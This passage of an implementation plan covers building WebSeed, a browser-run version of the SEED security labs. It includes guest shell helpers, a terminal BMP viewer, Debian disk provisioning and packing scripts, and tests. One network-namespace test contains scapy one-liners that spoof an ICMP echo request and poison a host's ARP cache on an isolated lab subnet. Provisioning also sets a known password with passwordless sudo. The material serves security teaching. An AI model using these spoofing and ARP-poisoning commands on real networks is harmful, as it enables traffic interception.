	return 1
}
```

- [ ] **Step 4: Write `hostrc`, `seedsh` and `seedhosts`**

`disk/rootfs/usr/local/lib/seed/hostrc`:

```bash
# /usr/local/lib/seed/hostrc: the start-up file of seedsh's shell.
[ ! -r /etc/bash.bashrc ] || . /etc/bash.bashrc
[ ! -r ~/.bashrc ] || . ~/.bashrc
PS1='\u@'"$SEED_HOST"':\w\$ '
```

`disk/rootfs/usr/local/bin/seedsh`:

```bash
#!/bin/bash
# seedsh HOST: a root shell inside HOST's network namespace, as SEED's docksh
# gives a shell inside a container. seedhosts lists the hosts.
set -eu
if [ $# -ne 1 ]; then
	echo "usage: seedsh HOST (seedhosts lists the hosts)" >&2
	exit 2
fi
if [ ! -e "/run/netns/$1" ]; then
	echo "seedsh: no host named $1 (seedhosts lists the hosts)" >&2
	exit 1
fi
[ "$(id -u)" = 0 ] || exec sudo -n "$0" "$@"
cd /root
exec ip netns exec "$1" env SEED_HOST="$1" HOME=/root USER=root LOGNAME=root bash --rcfile /usr/local/lib/seed/hostrc -i
```

`disk/rootfs/usr/local/bin/seedhosts`:

```bash
#!/bin/bash
# seedhosts: the lab's hosts (network namespaces) and their IPv4 addresses, as
# SEED's dockps lists containers. "main" is this machine, the attacker.
set -eu
[ "$(id -u)" = 0 ] || exec sudo -n "$0" "$@"
addrs() {
	ip "$@" -4 -o addr show | awk '$2 != "lo" { sub(/\/.*/, "", $4); print $4 }' | paste -sd ' ' -
}
printf '%-10s %s\n' main "$(addrs)"
for host in $(ip netns list | awk '{print $1}' | sort); do
	printf '%-10s %s\n' "$host" "$(addrs -n "$host")"
done
```

- [ ] **Step 5: Write `seedview`**

`disk/rootfs/usr/local/bin/seedview`:

```python
#!/usr/bin/env python3
"""seedview FILE.bmp [WIDTH]: show a BMP picture in the terminal, in 24-bit colour.

WebSeed's stand-in for SEED's image viewer (eog), since the lab machine has no
desktop. Reads uncompressed BMPs with 8, 24 or 32 bits per pixel. Each
character cell shows two pixels, one above the other, with the upper half
block character. An encrypted body after a valid header shows as whatever
colours its bytes make, which is the point of the Secret-Key lab's Task 3."""
import shutil
import struct
import sys


def load(path):
    data = open(path, "rb").read()
    if len(data) < 54 or data[:2] != b"BM":
        sys.exit(f"seedview: {path} is not a BMP file")
    (offset,) = struct.unpack_from("<I", data, 10)
    header_size, width, height, _planes, bpp, compression = struct.unpack_from("<IiiHHI", data, 14)
    if bpp not in (8, 24, 32) or compression not in (0, 3) or width <= 0 or height == 0:
        sys.exit(f"seedview: {path}: only uncompressed 8, 24 and 32-bit BMPs are supported")
    palette = []
    if bpp == 8:
        (colours,) = struct.unpack_from("<I", data, 46)
        base = 14 + header_size
        palette = [(data[base + 4 * i + 2], data[base + 4 * i + 1], data[base + 4 * i]) for i in range(colours or 256)]
    row_size = (width * bpp + 31) // 32 * 4
    bottom_up = height > 0
    height = abs(height)

    def pixel(x, y):
        row = height - 1 - y if bottom_up else y
        i = offset + row * row_size + x * bpp // 8
        if i + bpp // 8 > len(data):
            return (0, 0, 0)
        if bpp == 8:
            return palette[data[i]] if data[i] < len(palette) else (0, 0, 0)
        return (data[i + 2], data[i + 1], data[i])

    return width, height, pixel


def main():
    if len(sys.argv) not in (2, 3):
        sys.exit("usage: seedview FILE.bmp [WIDTH]")
    width, height, pixel = load(sys.argv[1])
    cols = int(sys.argv[2]) if len(sys.argv) == 3 else min(width, shutil.get_terminal_size((80, 24)).columns)
    scale = width / cols
    rows = max(2, round(height / scale))
    lines = []
    for r in range(0, rows - rows % 2, 2):
        cells = []
        for c in range(cols):
            x = min(width - 1, int(c * scale))
            top = pixel(x, min(height - 1, int(r * scale)))
            bottom = pixel(x, min(height - 1, int((r + 1) * scale)))
            cells.append("\x1b[38;2;%d;%d;%dm\x1b[48;2;%d;%d;%dm▀" % (top + bottom))
        lines.append("".join(cells) + "\x1b[0m")
    sys.stdout.write("\n".join(lines) + "\n")


main()
```

- [ ] **Step 6: Make the commands executable, and run the test**

```bash
chmod 755 disk/rootfs/usr/local/bin/seedsh disk/rootfs/usr/local/bin/seedhosts disk/rootfs/usr/local/bin/seedview
node --test test/vm/helpers.test.ts
```

Expected: 9 tests pass. If `seed_daemon`'s pid is not the daemon's own (`ps -o comm=` prints `bash` instead of `sleep`), the subshell was a process-group leader, so `setsid` forked. Keep `exec setsid` and find out why the subshell led its group (`set -m` in the caller is one cause). Do not switch to `setsid --fork`: the pid must be the daemon's own, because Buffer Overflow's checks look up its children.

- [ ] **Step 7: Commit**

```bash
git add disk/rootfs test/vm/helpers.test.ts
git commit -m "feat: guest helpers for lab setup (lab.sh, seedsh, seedhosts, seedview)

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>"
```

---

### Task 6: Disk build

**Files:**
- Create: `disk/packages.txt`, `disk/provision.sh`, `disk/pack.sh`, `disk/build.ts`
- Test: `test/vm/disk.test.ts`

**Interfaces:**
- Consumes: `bootVm`, `newDataDisk`, `debianImage`, `sh`, `stream` (Task 4); `disk/rootfs` (Task 5); `OUT`, `ROOT`, `diskPath()` (Task 1).
- Produces:
  - `out/disk/seed.erofs`
  - `out/disk/disk.json`: `{ file, size, sha256, id, unkernel, debian, snapshot, built }`, where `id` is the image id written in the image and `debian` is the base image's id.
  - `out/disk/packages.tsv`: `package<TAB>version` lines.
  - `out/build/provision.img` and `provision.stamp`: the provisioned data disk, reused while `packages.txt`, `provision.sh`, `rootfs/` and the unkernel version are unchanged.
- The disk's contract for later tasks:
  - `/usr/lib/kw-distro` is `seed`.
  - User `seed` (uid 1001: unkernel's `user` already has 1000), password `dees`, in group `sudo`, with passwordless sudo.
  - The helpers from Task 5 are in `/usr/local`.
  - The packages in `packages.txt` are installed.
  - No service starts at boot.
  - `/etc/bash.bashrc` appends history after every command.

How the build works (spec 5.2):
1. Boot 1 runs unkernel's Debian with a new data disk (the bundled 4 GiB template; provisioning and packing need about 2 GiB of it), the network, 2048 MiB and 4 CPUs, and `disk/` read-only at `/opt/build`. `provision.sh` installs everything into the root overlay's upper layer, `/data/distros/debian/upper`.
2. Boot 2 uses the same disks with `kw.root=initramfs`, so that upper layer is not in use, and mounts `out/disk` at `/out`. `pack.sh` mounts a read-only overlay of the upper layer and Debian's image at `/run/kw-lower/kw/distro`, without unkernel's `/kw/layer`. It runs `mkfs.erofs` from that view through the view's own dynamic loader, since the running root is plain Debian.

- [ ] **Step 1: Write the failing disk test**

`test/vm/disk.test.ts`:

```ts
import { describe, test, before, after } from "node:test";
import assert from "node:assert/strict";
import { readFileSync, statSync } from "node:fs";
import { dirname, join } from "node:path";
import { diskPath } from "../../src/paths.ts";
import { bootVm, run, sh, type Vm } from "../../src/vm/boot.ts";

/** A w x h 24-bit BMP; pixels[y][x] = [r, g, b], top row first. */
function bmp24(pixels: number[][][]): Uint8Array {
  const h = pixels.length;
  const w = pixels[0].length;
  const rowSize = Math.ceil((w * 3) / 4) * 4;
  const out = new Uint8Array(54 + rowSize * h);
  const v = new DataView(out.buffer);
  out[0] = 0x42;
  out[1] = 0x4d;
  v.setUint32(2, out.length, true);
  v.setUint32(10, 54, true);
  v.setUint32(14, 40, true);
  v.setInt32(18, w, true);
  v.setInt32(22, h, true);
  v.setUint16(26, 1, true);
  v.setUint16(28, 24, true);
  for (let y = 0; y < h; y++) {
    for (let x = 0; x < w; x++) {
      const [r, g, b] = pixels[y][x];
      const i = 54 + (h - 1 - y) * rowSize + x * 3;
      out[i] = b;
      out[i + 1] = g;
      out[i + 2] = r;
    }
  }
  return out;
}

describe("the WebSeed disk", { timeout: 900_000 }, () => {
  let m: Vm;
  before(async () => {
    m = await bootVm({ memoryMiB: 512, cpus: 2 });
  });
  after(async () => {
    await m?.stop();
  });

  test("is named seed and carries its build id", async () => {
    const meta = JSON.parse(readFileSync(join(dirname(diskPath()), "disk.json"), "utf8"));
    assert.equal((await sh(m.vm, "cat /usr/lib/kw-distro")).trim(), "seed");
    assert.equal((await sh(m.vm, "cat /usr/lib/kw-image")).trim(), meta.id);
    assert.equal(meta.size, statSync(diskPath()).size);
  });

  test("is within the size estimate", () => {
    const mb = statSync(diskPath()).size / 1e6;
    console.log(`seed.erofs: ${mb.toFixed(1)} MB`);
    assert.ok(mb <= 350, `${mb} MB`);
  });

  test("has the seed account, password dees, with sudo", async () => {
    assert.equal(await sh(m.vm, "id -un; sudo -n id -un", { user: "seed" }), "seed\nroot\n");
    assert.equal((await sh(m.vm, "getent passwd seed | cut -d: -f6,7")).trim(), "/home/seed:/bin/bash");
    const ok = await sh(m.vm, `h=$(getent shadow seed | cut -d: -f2); perl -e 'print crypt("dees", $ARGV[0]) eq $ARGV[0] ? "ok" : "bad"' "$h"`);
    assert.equal(ok, "ok");
  });

  test("has the tools the pilot labs use", async () => {
    await sh(m.vm, "for c in gcc g++ make gdb python3 openssl xxd hexdump file tcpdump nc telnet ping netstat ss iptables killall nano zsh mkfs.erofs; do command -v $c >/dev/null || { echo missing $c; exit 1; }; done");
    await sh(m.vm, "test -x /usr/sbin/inetd && test -x /usr/sbin/telnetd && grep -E '^telnet[[:space:]]' /etc/inetd.conf");
    await sh(m.vm, "python3 -c 'import scapy.all, Crypto.Cipher.AES'", { timeoutMs: 180_000 });
    await sh(m.vm, [
      "cd /tmp",
      "printf 'int main(void) { return 0; }\\n' > t.c",
      "gcc -static -o t t.c && ./t",
      "printf '#include <openssl/evp.h>\\nint main(void) { return EVP_aes_128_cbc() ? 0 : 1; }\\n' > e.c",
      "gcc -o e e.c -lcrypto && ./e",
    ].join(" && "), { timeoutMs: 180_000 });
  });

  test("has the helpers", async () => {
    assert.equal(await sh(m.vm, "stat -c %a /usr/local/bin/seedsh /usr/local/bin/seedhosts /usr/local/bin/seedview"), "755\n755\n755\n");
    await sh(m.vm, "test -r /usr/local/lib/seed/lab.sh && test -r /usr/local/lib/seed/hostrc");
  });

  test("seedview shows a BMP in colour", async () => {
    const red = [255, 0, 0], green = [0, 255, 0], blue = [0, 0, 255], white = [255, 255, 255];
    await sh(m.vm, "cat > /tmp/t.bmp", { input: bmp24([[red, green], [blue, white]]) });
    const out = await sh(m.vm, "seedview /tmp/t.bmp 2");
    assert.equal(out, "\x1b[38;2;255;0;0m\x1b[48;2;0;0;255m▀\x1b[38;2;0;255;0m\x1b[48;2;255;255;255m▀\x1b[0m\n");
  });

  test("starts no services at boot", async () => {
    assert.equal(await sh(m.vm, "pgrep -x inetd || true"), "");
    assert.doesNotMatch(await sh(m.vm, "ls /etc/rc2.d"), /^S\d\dopenbsd-inetd$/m);
  });

  test("writes shell history after every command", async () => {
    // The shell is killed, so only PROMPT_COMMAND's "history -a" can have saved the line.
    await run(m.vm, "bash -i", { user: "seed", input: "echo webseed-history-marker\nkill -9 $$\n" });
    assert.match(await sh(m.vm, "cat ~/.bash_history", { user: "seed" }), /echo webseed-history-marker/);
  });

  test("left no build state behind", async () => {
    assert.equal((await sh(m.vm, "ls /etc/apt/sources.list.d")).trim(), "debian.sources");
    assert.equal(await sh(m.vm, "ls -A /opt"), "");
    assert.equal(await sh(m.vm, "ls /var/tmp"), "");
  });
});
```

- [ ] **Step 2: Run it to see it fail**

Run: `node --test test/vm/disk.test.ts`
Expected: FAIL, with `out/disk/seed.erofs does not exist: run "npm run disk:build"`.

- [ ] **Step 3: Write `packages.txt`**

`disk/packages.txt`:

```
# Debian packages on the WebSeed disk, installed by provision.sh without
# recommends. One per line; "#" starts a comment. Later labs add theirs.

# Compiling and debugging (software labs; Secret-Key Task 7)
build-essential
gdb
libssl-dev

# Python for attack scripts
python3
python3-pycryptodome
python3-scapy

# Tools SEED's handouts use
bsdextrautils
file
nano
openssl
psmisc
xxd
zsh

# Networking
iproute2
iptables
iputils-ping
net-tools
netcat-openbsd
tcpdump
telnet

# Telnet servers for the network labs
openbsd-inetd
inetutils-telnetd
login

# For pack.sh
erofs-utils
```

- [ ] **Step 4: Write `provision.sh`**

`disk/provision.sh`:

```bash
#!/bin/bash
# provision.sh: runs as root in the first build boot of unkernel's Debian, with
# disk/ mounted read-only at /opt/build and a network (the only time a guest
# has one). What it changes lands in the root overlay's upper layer on the
# build's data disk, which pack.sh turns into seed.erofs.
set -euo pipefail
export DEBIAN_FRONTEND=noninteractive
src=/opt/build
sources=/etc/apt/sources.list.d/debian.sources

# 1. apt reads a fixed date of snapshot.debian.org: the date unkernel's Debian
#    image was made from, which its debian.sources names. The same unkernel
#    version therefore always gives the same package versions. pack.sh puts
#    the image's own apt configuration back.
snapshot=$(sed -n 's|^# http://snapshot.debian.org/archive/debian/\([0-9]\{8\}T[0-9]\{6\}Z\)$|\1|p' "$sources" | head -n 1)
keyring=$(sed -n 's/^Signed-By: //p' "$sources" | head -n 1)
if [ -z "$snapshot" ] || [ -z "$keyring" ]; then
	echo "provision: cannot read the snapshot date and keyring from $sources" >&2
	exit 1
fi
echo "provision: Debian snapshot $snapshot"
rm -f "$sources"
cat >/etc/apt/sources.list.d/seed-snapshot.sources <<EOF
Types: deb
URIs: https://snapshot.debian.org/archive/debian/$snapshot/
Suites: trixie trixie-updates
Components: main
Signed-By: $keyring
Check-Valid-Until: no

Types: deb
URIs: https://snapshot.debian.org/archive/debian-security/$snapshot/
Suites: trixie-security
Components: main
Signed-By: $keyring
Check-Valid-Until: no
EOF
apt-get -o Acquire::Retries=5 update

# 2. Install, with services kept from starting now (policy-rc.d) and at boot
#    (every start link the packages add to rc2.d is disabled).
before=$(ls /etc/rc2.d)
printf '#!/bin/sh\nexit 101\n' >/usr/sbin/policy-rc.d
chmod 755 /usr/sbin/policy-rc.d
mapfile -t packages < <(sed 's/#.*//; s/[[:space:]]//g; /^$/d' "$src/packages.txt")
apt-get -o Acquire::Retries=5 install -y --no-install-recommends "${packages[@]}"
rm -f /usr/sbin/policy-rc.d
for link in /etc/rc2.d/S*; do
	[ -e "$link" ] || continue
	name=$(basename "$link")
	grep -xF "$name" <<<"$before" >/dev/null || update-rc.d "${name#S[0-9][0-9]}" disable
done

# 3. The seed account, as in SEED's VM and containers: password dees, and sudo
#    without a password.
id -u seed >/dev/null 2>&1 || useradd --create-home --shell /bin/bash --groups sudo seed
echo 'seed:dees' | chpasswd
printf 'seed ALL=(ALL:ALL) NOPASSWD: ALL\n' >/etc/sudoers.d/seed
chmod 440 /etc/sudoers.d/seed

# 4. WebSeed's helpers.
(cd "$src/rootfs" && find . -type f) | while IFS= read -r f; do
	case $f in
	./usr/local/bin/*) mode=0755 ;;
	*) mode=0644 ;;
	esac
	install -D -o root -g root -m "$mode" "$src/rootfs/$f" "/${f#./}"
done

# 5. Shell history written after every command, so Export always has it.
if ! grep '^# WebSeed: history' /etc/bash.bashrc >/dev/null; then
	cat >>/etc/bash.bashrc <<'EOF'
# WebSeed: history is written after every command, so Export always has it.
shopt -s histappend
HISTSIZE=10000
HISTFILESIZE=10000
case ";${PROMPT_COMMAND:-};" in
*";history -a;"*) ;;
*) PROMPT_COMMAND="history -a${PROMPT_COMMAND:+;$PROMPT_COMMAND}" ;;
esac
EOF
fi
echo "provision: done"
```

- [ ] **Step 5: Write `pack.sh`**

`disk/pack.sh`:

```bash
#!/bin/bash
# pack.sh OUT IMAGE-ID: runs as root in the second build boot
# (kw.root=initramfs), where provision.sh's changes are on the data disk but
# not in use. Packs unkernel's Debian image plus those changes, without
# unkernel's own runtime layer (/kw/layer, which every boot puts on top), into
# OUT/seed.erofs, and lists the installed packages in OUT/packages.tsv.
set -euo pipefail
out=$1 id=$2
upper=/data/distros/debian/upper
distro=/run/kw-lower/kw/distro
mnt=/run/seed-pack

[ "$(cat /usr/lib/kw-distro)" = debian ] || { echo "pack: the running image is not unkernel's Debian" >&2; exit 1; }
[ -d "$upper/usr" ] || { echo "pack: no provisioned changes in $upper" >&2; exit 1; }
[ -f "$distro/usr/lib/kw-distro" ] || { echo "pack: unkernel's Debian image is not at $distro" >&2; exit 1; }
if grep -F "upperdir=$upper," /proc/mounts >/dev/null; then
	echo "pack: $upper is in use: boot with kw.root=initramfs" >&2
	exit 1
fi

# 1. The image's identity: unkernel keeps a distro's changes under its name.
mkdir -p "$upper/usr/lib"
printf 'seed\n' >"$upper/usr/lib/kw-distro"
printf '%s\n' "$id" >"$upper/usr/lib/kw-image"

# 2. Drop the build's run-time state, so the image's own versions show through.
for p in etc/apt/sources.list.d var/lib/apt/lists var/cache/apt var/log/apt var/log/dpkg.log \
	var/log/alternatives.log var/tmp etc/machine-id var/lib/dbus/machine-id etc/resolv.conf \
	etc/hostname var/lib/dhcp root/.bash_history root/.cache opt/build; do
	rm -rf "${upper:?}/$p"
done

# 3. A read-only view of Debian plus the changes, without unkernel's layer.
mkdir -p "$mnt" /data/pack-tmp
mount -t overlay overlay -o "lowerdir=$upper:$distro,redirect_dir=off,metacopy=off,xino=off" "$mnt"
# mkfs.erofs's temporary files go to the data disk, not to the RAM of /tmp.
mount --bind /data/pack-tmp /tmp
trap 'umount /tmp; umount "$mnt"' EXIT
[ -x "$mnt/usr/bin/mkfs.erofs" ] || { echo "pack: mkfs.erofs is not installed (packages.txt needs erofs-utils)" >&2; exit 1; }

# 4. Pack, with mkfs.erofs and its libraries from the view, run through the
#    view's dynamic loader: the running root is plain Debian.
in_view() {
	"$mnt/usr/lib/aarch64-linux-gnu/ld-linux-aarch64.so.1" --library-path "$mnt/usr/lib/aarch64-linux-gnu" "$mnt$1" "${@:2}"
}
opts=(-zzstd,level=15 -C131072 -Efragments -L kwroot)
if { in_view /usr/bin/mkfs.erofs --help 2>&1 || true; } | grep -- '--workers' >/dev/null; then
	opts+=("--workers=$(nproc)")
fi
rm -f /data/seed.erofs
in_view /usr/bin/mkfs.erofs "${opts[@]}" /data/seed.erofs "$mnt"
in_view /usr/bin/fsck.erofs /data/seed.erofs
cp /data/seed.erofs "$out/seed.erofs.tmp"
mv "$out/seed.erofs.tmp" "$out/seed.erofs"
rm -f /data/seed.erofs

# 5. What is installed, for provenance.
dpkg-query --admindir="$mnt/var/lib/dpkg" -W -f '${Package}\t${Version}\n' >"$out/packages.tsv"
sync
echo "pack: done ($(du -h "$out/seed.erofs" | cut -f1))"
```

- [ ] **Step 6: Write `build.ts`**

`disk/build.ts`:

```ts
// Builds out/disk/seed.erofs inside unkernel (spec 5.2); Node only hosts the
// guest. Boot 1 installs SEED's tools on unkernel's Debian (provision.sh, with
// a network). Boot 2 (kw.root=initramfs) packs Debian plus those changes
// (pack.sh). Boot 1 is skipped while its inputs are unchanged.
// Usage: node disk/build.ts [--force]
import { createHash } from "node:crypto";
import { createReadStream, existsSync, mkdirSync, readFileSync, readdirSync, rmSync, statSync, writeFileSync } from "node:fs";
import { join, relative } from "node:path";
import { nodeFs } from "unkernel/node";
import { OUT, ROOT } from "../src/paths.ts";
import { bootVm, debianImage, newDataDisk, sh, stream } from "../src/vm/boot.ts";

const DISK = join(ROOT, "disk");
const BUILD = join(OUT, "build");
const DEST = join(OUT, "disk");

function filesUnder(dir: string): string[] {
  return readdirSync(dir, { withFileTypes: true }).flatMap((e) =>
    e.isDirectory() ? filesUnder(join(dir, e.name)) : [join(dir, e.name)],
  );
}

function unkernelVersion(): string {
  return JSON.parse(readFileSync(join(ROOT, "node_modules", "unkernel", "package.json"), "utf8")).version;
}

/** A hash of the named disk/ files (and every file under disk/rootfs) and the unkernel version. */
function stamp(names: string[]): string {
  const h = createHash("sha256");
  h.update(`unkernel ${unkernelVersion()}\n`);
  const files = [...names, ...filesUnder(join(DISK, "rootfs")).map((f) => relative(DISK, f))].sort();
  for (const f of files) {
    h.update(`${f}\n`);
    h.update(readFileSync(join(DISK, f)));
  }
  return h.digest("hex");
}

function sha256File(path: string): Promise<string> {
  return new Promise((resolve, reject) => {
    const h = createHash("sha256");
    createReadStream(path)
      .on("data", (chunk) => h.update(chunk))
      .on("end", () => resolve(h.digest("hex")))
      .on("error", reject);
  });
}

async function main() {
  const force = process.argv.includes("--force");
  mkdirSync(BUILD, { recursive: true });
  mkdirSync(DEST, { recursive: true });
  const debian = await debianImage();
  const data = join(BUILD, "provision.img");
  const stampFile = join(BUILD, "provision.stamp");
  const provisionStamp = stamp(["packages.txt", "provision.sh"]);
  const id = `seed-${stamp(["packages.txt", "provision.sh", "pack.sh"]).slice(0, 12)}`;
  const build = { "/opt/build": { fs: nodeFs(DISK), readOnly: true } };

  const upToDate = !force && existsSync(data) && existsSync(stampFile) && readFileSync(stampFile, "utf8") === provisionStamp;
  if (upToDate) {
    console.log("boot 1: skipped, the provisioned data disk is up to date");
  } else {
    rmSync(data, { force: true });
    rmSync(stampFile, { force: true });
    await newDataDisk(data);
    console.log("boot 1: provision.sh");
    const m = await bootVm({ distro: debian, dataDisk: data, memoryMiB: 2048, cpus: 4, net: true, mounts: build });
    try {
      const code = await stream(m.vm, "bash", ["/opt/build/provision.sh"]);
      if (code !== 0) throw new Error(`provision.sh failed (exit ${code})\n${m.console()}`);
      if (!(await m.vm.sync({ timeout: 300_000 }))) throw new Error("the data disk did not flush");
    } finally {
      await m.stop();
    }
    writeFileSync(stampFile, provisionStamp);
  }

  console.log("boot 2: pack.sh");
  rmSync(join(DEST, "seed.erofs"), { force: true });
  let snapshot = "";
  let base = "";
  const m = await bootVm({
    distro: debian,
    dataDisk: data,
    memoryMiB: 2048,
    cpus: 4,
    cmdline: "kw.root=initramfs",
    mounts: { ...build, "/out": nodeFs(DEST) },
  });
  try {
    const code = await stream(m.vm, "bash", ["/opt/build/pack.sh", "/out", id]);
    if (code !== 0) throw new Error(`pack.sh failed (exit ${code})\n${m.console()}`);
    snapshot = (await sh(m.vm, "sed -n 's|^# http://snapshot.debian.org/archive/debian/\\([0-9T]*Z\\)$|\\1|p' /etc/apt/sources.list.d/debian.sources | head -n 1")).trim();
    base = (await sh(m.vm, "cat /usr/lib/kw-image")).trim();
    await m.vm.sync({ timeout: 300_000 });
  } finally {
    await m.stop();
  }

  const file = join(DEST, "seed.erofs");
  const meta = {
    file: "seed.erofs",
    size: statSync(file).size,
    sha256: await sha256File(file),
    id,
    unkernel: unkernelVersion(),
    debian: base,
    snapshot,
    built: new Date().toISOString(),
  };
  writeFileSync(join(DEST, "disk.json"), `${JSON.stringify(meta, null, 2)}\n`);
  console.log(meta);
}

await main();
```

- [ ] **Step 7: Build the disk (outside the sandbox, in the background)**

Run: `npm run disk:build` (allow up to 90 minutes, in the background, outside the sandbox).
Expected:
- The output ends with the `disk.json` object.
- `out/disk/seed.erofs` exists and `out/disk/packages.tsv` lists the packages.
- `provision.sh` printed `provision: Debian snapshot 2026...Z` and `provision: done`.
- `pack.sh` printed `pack: done (...)`.

If `pack.sh` fails at the overlay mount, read `dmesg` in a test boot. If the lower layers cannot be stacked this way, the spec's fallback (section 15) is to attach Debian's image as a second read-only disk in boot 2 and use its mount as the lower layer. Report it before changing course.

- [ ] **Step 8: Run the disk test**

Run: `node --test test/vm/disk.test.ts`
Expected: 9 tests pass, and the size line prints. Record the size and the boot's `bytesReadAtPrompt` in the task report.

- [ ] **Step 9: Type check and commit**

```bash
npm run typecheck
git add disk/packages.txt disk/provision.sh disk/pack.sh disk/build.ts test/vm/disk.test.ts
git commit -m "feat: build seed.erofs inside unkernel

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>"
```

---

### Task 7: Spike S2, network namespaces

**Files:**
- Test: `test/vm/s2-netns.test.ts`

**Interfaces:**
- Consumes: `bootVm`, `run`, `sh` (Task 4); the disk (Task 6); `lab.sh` (Task 5).

S2's pass condition, as changed in the spec: bridge plus three namespaces, and ping works. `tcpdump` on the bridge in the main namespace sees A↔B traffic. A scapy spoofed ICMP echo request makes A reply to the spoofed source. ARP poisoning changes A's cache.

- [ ] **Step 1: Write the test**

`test/vm/s2-netns.test.ts`:

```ts
import { describe, test, before, after } from "node:test";
import assert from "node:assert/strict";
import { bootVm, sh, type Vm } from "../../src/vm/boot.ts";

const LIB = ". /usr/local/lib/seed/lab.sh; set -euo pipefail; ";
/** Waits for tcpdump (started with stderr to FILE) to print "listening on". */
const waitListening = (file: string) => `for i in $(seq 300); do grep -q 'listening on' ${file} 2>/dev/null && break; sleep 0.1; done`;

describe("S2: bare network namespaces in unkernel", { timeout: 1_200_000 }, () => {
  let m: Vm;
  before(async () => {
    m = await bootVm({ memoryMiB: 1024, cpus: 2 });
    await sh(m.vm, LIB + [
      "seed_lan seednet 10.9.0.1/24",
      "seed_host hosta seednet 10.9.0.5/24 10.9.0.1",
      "seed_host hostb seednet 10.9.0.6/24 10.9.0.1",
      "seed_host hostm seednet 10.9.0.105/24 10.9.0.1",
    ].join("; "));
  });
  after(async () => {
    await m?.stop();
  });

  test("ping works between hosts and with the main namespace", async () => {
    await sh(m.vm, "ip netns exec hosta ping -c 2 -W 3 10.9.0.6 && ip netns exec hosta ping -c 1 -W 3 10.9.0.1 && ping -c 1 -W 3 10.9.0.105");
  });

  test("tcpdump on the bridge sees traffic between two hosts", async () => {
    const out = await sh(m.vm, [
      "tcpdump -i seednet -nn -l -c 4 'icmp and host 10.9.0.5 and host 10.9.0.6' > /tmp/s2-dump 2> /tmp/s2-dump-err &",
      waitListening("/tmp/s2-dump-err"),
      "ip netns exec hosta ping -c 3 -i 0.5 10.9.0.6 > /dev/null",
      "wait",
      "cat /tmp/s2-dump",
    ].join("\n"), { timeoutMs: 120_000 });
    assert.match(out, /10\.9\.0\.5 > 10\.9\.0\.6: ICMP echo request/);
    assert.match(out, /10\.9\.0\.6 > 10\.9\.0\.5: ICMP echo reply/);
  });

  test("a spoofed echo request makes A reply to the spoofed source", async () => {
    const out = await sh(m.vm, [
      "ip netns exec hostb timeout 170 tcpdump -i eth0 -nn -l -c 1 'icmp[icmptype] == icmp-echoreply and src 10.9.0.5' > /tmp/s2-reply 2> /tmp/s2-reply-err &",
      waitListening("/tmp/s2-reply-err"),
      `python3 -c 'from scapy.all import IP, ICMP, send; send(IP(src="10.9.0.6", dst="10.9.0.5")/ICMP(id=0x5eed, seq=1), verbose=0)'`,
      "wait",
      "cat /tmp/s2-reply",
    ].join("\n"), { timeoutMs: 180_000 });
    assert.match(out, /10\.9\.0\.5 > 10\.9\.0\.6: ICMP echo reply, id 24301/);
  });

  test("a spoofed ARP reply poisons A's cache", async () => {
    const out = await sh(m.vm, [
      "ip netns exec hosta ping -c 1 -W 3 10.9.0.6 > /dev/null",
      "sleep 2",
      "amac=$(ip netns exec hosta cat /sys/class/net/eth0/address)",
      "mmac=$(ip netns exec hostm cat /sys/class/net/eth0/address)",
      `ip netns exec hostm python3 -c "from scapy.all import Ether, ARP, sendp; sendp(Ether(src='$mmac', dst='$amac')/ARP(op=2, psrc='10.9.0.6', hwsrc='$mmac', pdst='10.9.0.5', hwdst='$amac'), iface='eth0', verbose=0)"`,
      "sleep 1",
      'echo "M=$mmac"',
      "ip -n hosta neigh show 10.9.0.6",
    ].join("\n"), { timeoutMs: 180_000 });
    const mmac = /^M=(\S+)$/m.exec(out)?.[1];
    assert.ok(mmac, out);
    assert.match(out, new RegExp(`lladdr ${mmac}`));
  });
});
```

- [ ] **Step 2: Run it**

Run: `node --test test/vm/s2-netns.test.ts`
Expected: 4 tests pass. If any fails, that is a spike result. Report what fails and why, from the test output and `dmesg`, before the network labs (Task 11) start. Do not weaken the assertions.

- [ ] **Step 3: Commit**

```bash
git add test/vm/s2-netns.test.ts
git commit -m "test: spike S2, namespaces, sniffing and spoofing in unkernel

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>"
```

---

### Task 8: Lab runtime and generic smoke test

**Files:**
- Create: `src/vm/lab.ts`, `scripts/build-labs.ts`
- Test: `test/vm/lab-runtime.test.ts` (fixture lab), `test/vm/labs-smoke.test.ts` (every lab in `labs/`)

**Interfaces:**
- Consumes: `Lab`, `LabFile`, `loadLab`, `loadLabs`, `byPath` (Task 3); `makeBundle`, `bundleToTree` (Task 3); `bootVm`, `newDataDisk`, `run`, `stream`, `RunResult`, `Vm` (Task 4); `diskPath`, `OUT` (Task 1).
- Produces:
  ```ts
  const PREBUILT_DIR: string                  // out/prebuilt
  function prebuiltStamp(lab: Lab): string     // hash of build.sh, service/**, files/** and the disk's size and mtime
  function buildPrebuilt(lab: Lab, opts?: { force?: boolean }): Promise<"built" | "up to date" | "none">
  function prebuiltFiles(lab: Lab): LabFile[]  // [] without build.sh; throws if missing or stale
  interface LabVm extends Vm { lab: Lab; setup: RunResult; dataDisk: string; close(): Promise<void> }
  interface CheckResult { passed: boolean; hint: string /* first 20 lines */; ms: number }
  function startLab(lab: Lab, opts?: { dataDisk?: string }): Promise<LabVm>  // fresh temp data disk by default
  function runSetup(m: Vm): Promise<RunResult>       // bash /opt/seed/lab/setup.sh as root, 120 s limit
  function runCheck(m: Vm, id: string): Promise<CheckResult>  // spec 8.5
  ```
- `build.sh` contract: it runs as root in a build guest booted from the disk, with the lab at `/opt/seed/lab-src` (read-only) and its output directory as `$1`. It may read only `build.sh`, `service/` and `files/`, which are what `prebuiltStamp` hashes.

- [ ] **Step 1: Write the failing runtime test**

`test/vm/lab-runtime.test.ts`:

```ts
import { describe, test, before } from "node:test";
import assert from "node:assert/strict";
import { join } from "node:path";
import { ROOT } from "../../src/paths.ts";
import { loadLab, type Lab } from "../../src/lab/load.ts";
import { sh } from "../../src/vm/boot.ts";
import { buildPrebuilt, prebuiltFiles, runCheck, startLab } from "../../src/vm/lab.ts";

const FIXTURE = join(ROOT, "test", "fixtures", "labs", "hello");

describe("the lab runtime, with the fixture lab", { timeout: 1_200_000 }, () => {
  let lab: Lab;
  before(async () => {
    lab = await loadLab(FIXTURE);
    await buildPrebuilt(lab);
  });

  test("build.sh's output becomes the bundle's prebuilt/, and is reused", async () => {
    assert.deepEqual(prebuiltFiles(lab).map((f) => f.path), ["hello"]);
    assert.equal(await buildPrebuilt(lab), "up to date");
  });

